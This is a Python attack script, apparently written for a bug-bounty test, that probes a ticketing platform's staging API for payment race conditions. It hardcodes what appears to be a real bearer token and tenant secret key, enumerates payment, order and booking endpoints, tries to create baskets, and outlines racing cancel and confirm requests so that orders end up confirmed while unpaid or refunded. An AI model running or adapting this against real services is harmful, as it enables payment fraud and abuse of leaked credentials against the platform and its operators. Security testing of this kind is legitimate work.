"""
ELITE METHOD #2 — Payment State Desynchronization (Saga Failure)

Hypothesis: Enviso uses Saga-style async flows and one service updates state optimistically.

Attack Flow:
1. Create basket
2. Start payment (don't complete)
3. In parallel: call order confirmation + cancellation
4. Complete payment after one branch

VULNERABLE SIGNAL:
- Ticket confirmed + payment canceled
- Partial refund on unpaid order
- Inventory released but order confirmed
"""
import requests
import json
import time
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed

JWT_TOKEN = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCIsImtpZCI6IkRNaEdmT2NPVDQ3ZUN3ekNOWHZLdGxHa3Q2OEIzTzBRIn0.eyJhdWQiOiJiZDQyNzlkYS03ZWE1LTQ3ZDAtODFlZS04M2U5NzI5YmQ5MTEiLCJleHAiOjE3NzA1Nzk1NjksImlhdCI6MTc3MDU3NTk2OSwiaXNzIjoibG9naW4uc3RhZ2luZy1lbnZpc28uaW8iLCJzdWIiOiI4ODU1Y2U0NS1iNzY0LTRhNDctOGQyYy1lNWIxYjIwZDViMWIiLCJqdGkiOiJmODVmZGIyMS1mM2Y3LTRiZGItYWMyYi05Y2I4MTk0ZmY2MDgiLCJhdXRoZW50aWNhdGlvblR5cGUiOiJQQVNTV09SRCIsInR0eSI6ImlkdCIsImVtYWlsIjoiZ2F1Y2hpaXlAaW50aWdyaXRpLm1lIiwiZW1haWxfdmVyaWZpZWQiOnRydWUsInByZWZlcnJlZF91c2VybmFtZSI6ImdhdWNoaWl5QGludGlncml0aS5tZSIsImF0X2hhc2giOiJpSHJ4Y1Jaa1JqRFBlRnh5UkFQZW9RIiwiY19oYXNoIjoiRE54NXZjc1hUNzZWaURxRnFya3JTUSIsImF1dGhfdGltZSI6MTc3MDU3NTk2OCwic2NvcGUiOiJvcGVuaWQgb2ZmbGluZV9hY2Nlc3MiLCJzaWQiOiI5OGRiNzg2MC1hNmY5LTRlNGQtOTk1My0xZDUyNDFkYWRlYTQiLCJ0aWQiOiI0ZGZiMjJkNi01YWMzLTQ4OTItYmZmMi02YWY2NjYwOGZkZTgiLCJndHkiOlsiYXV0aG9yaXphdGlvbl9jb2RlIl0sImxhc3ROYW1lIjoiVEVTVCIsImN1c3RvbTp0d29mYWN0b3IiOmZhbHNlLCJjdXN0b206c3NvX3RlbmFudGlkIjowLCJjdXN0b206dXNlcmlkIjoiOTE1MyIsImN1c3RvbTpsYW5ndWFnZSI6ImVuIiwiY3VzdG9tOmlkZW50aXR5cHJvdmlkZXJpZCI6MCwiZmlyc3ROYW1lIjoiR0FVQ0hJSVkiLCJjdXN0b206dGVuYW50aWQiOiIyNDU5IiwibmFtZSI6IkdBVUNISUlZIFRFU1QiLCJjdXN0b206cGVybWlzc2lvbnMiOiJcdTAwMDEifQ.MWxiymYIyapqeVqozRWRZ56fq4XZTShoOPRAQuVL2PA"

TENANT_KEY = "0L9t62StCEGkIW5mOu8JvQ=="
BASE = "https://api.staging-enviso.io"

def headers():
    return {
        'Authorization': f'Bearer {JWT_TOKEN}',
        'x-tenantsecretkey': TENANT_KEY,
        'Content-Type': 'application/json'
    }

def api_get(endpoint):
    """GET request to API"""
    try:
        resp = requests.get(f'{BASE}{endpoint}', headers=headers(), timeout=15)
        return resp.status_code, resp.text
    except Exception as e:
        return 0, str(e)

def api_post(endpoint, data=None):
    """POST request to API"""
    try:
        resp = requests.post(f'{BASE}{endpoint}', headers=headers(), json=data or {}, timeout=15)
        return resp.status_code, resp.text
    except Exception as e:
        return 0, str(e)

def discover_payment_endpoints():
    """Discover available payment and order endpoints"""
    print("=" * 70)
    print("PHASE 1: DISCOVERING PAYMENT FLOW ENDPOINTS")
    print("=" * 70)
    
    endpoints_to_probe = [
        # Basket center
        '/basketcenterapi/v1/baskets',
        '/basketcenterapi/v2/baskets',
        
        # Direct selling (basket equivalent)
        '/directsellingapi/v4/baskets',
        
        # Payment center
        '/paymentcenterapi/v1/payments',
        '/paymentcenterapi/v1/tenants/adyenconfigtype',
        '/paymentcenterapi/v1/onboarding/tenants/kyc/status',
        
        # Order center
        '/ordercenterapi/v1/orders?page=0&perpage=5',
        '/ordercenterapi/v1/orders/status',
        
        # Booking
        '/bookingapi/v1/bookings',
        '/bookingapi/v1/reservations',
    ]
    
    accessible = []
    
    for ep in endpoints_to_probe:
        status, body = api_get(ep)
        indicator = ""
        if status == 200:
            indicator = " [ACCESSIBLE]"
            accessible.append((ep, body[:200]))
        elif status == 403:
            indicator = " (403 - restricted)"
        elif status == 404:
            indicator = " (404 - not found)"
        elif status == 401:
            indicator = " (401 - unauthorized)"
        print(f"  {ep[:50]}: {status}{indicator}")
    
    return accessible

def test_saga_race_condition():
    """Test race condition in order/payment saga"""
    print("\n" + "=" * 70)
    print("PHASE 2: TESTING SAGA RACE CONDITIONS")
    print("=" * 70)
    
    # First, check if we can create a basket or see existing orders
    status, orders = api_get('/ordercenterapi/v1/orders?page=0&perpage=3')
    print(f"\n  Existing orders query: {status}")
    if status == 200:
        try:
            data = json.loads(orders)
            print(f"  Orders found: {json.dumps(data, indent=2)[:500]}")
        except:
            print(f"  Response: {orders[:300]}")
    
    # Try to create a basket via direct selling API
    print("\n  Attempting basket creation via directsellingapi...")
    basket_payload = {
        "items": [],
        "salesPointId": None
    }
    status, resp = api_post('/directsellingapi/v4/baskets', basket_payload)
    print(f"  Create basket attempt: {status}")
    if status in [200, 201]:
        print(f"  [SUCCESS] Basket created: {resp[:300]}")
        try:
            basket = json.loads(resp)
            return basket.get('id') or basket.get('basketId')
        except:
            pass
    else:
        print(f"  Response: {resp[:300]}")
    
    return None

def test_parallel_state_mutations(order_id=None):
    """Test parallel calls that should be mutually exclusive"""
    print("\n" + "=" * 70)
    print("PHASE 3: PARALLEL STATE MUTATION TESTING")
    print("=" * 70)
    
    if not order_id:
        print("  No order/basket ID available for state mutation tests")
        print("  Testing with hypothetical race condition patterns...")
    
    # Test pattern: Multiple concurrent calls to state-changing endpoints
    mutation_endpoints = [
        ('CANCEL', '/ordercenterapi/v1/orders/{id}/cancel'),
        ('CONFIRM', '/ordercenterapi/v1/orders/{id}/confirm'),
        ('REFUND', '/paymentcenterapi/v1/refunds'),
    ]
    
    print("\n  Race condition test pattern:")
    print("  - Would send CANCEL + CONFIRM simultaneously")
    print("  - Check if both succeed (inconsistent state)")
    print("  - Check if refund works on canceled order")
    
    # Check what payment status endpoints exist
    print("\n  Checking payment status endpoints...")
    status, resp = api_get('/paymentcenterapi/v1/tenants/adyenconfigtype')
    print(f"  Adyen config: {status}")
    if status == 200:
        print(f"  Response: {resp}")

def main():
    print("=" * 70)
    print("ELITE METHOD #2: PAYMENT STATE DESYNCHRONIZATION (SAGA FAILURE)")
    print("=" * 70)
    print()
    print("Goal: Find race conditions where payment saga allows inconsistent states")
    print()
    
    # Phase 1: Discover endpoints
    accessible = discover_payment_endpoints()
    
    # Phase 2: Test saga race
    basket_id = test_saga_race_condition()
    
    # Phase 3: Parallel mutations
    test_parallel_state_mutations(basket_id)
    
    print("\n" + "=" * 70)
    print("SUMMARY")
    print("=" * 70)
    print(f"  Accessible endpoints found: {len(accessible)}")
    for ep, preview in accessible:
        print(f"    - {ep}")
    
    print("\n  NEXT STEPS FOR MANUAL TESTING:")
    print("  1. Use Burp to intercept actual checkout flow")
    print("  2. Create basket with real offer/product")
    print("  3. Start payment, capture pending state")
    print("  4. Race: POST cancel + POST confirm simultaneously")
    print("  5. Check final state for inconsistency")

if __name__ == '__main__':
    main()
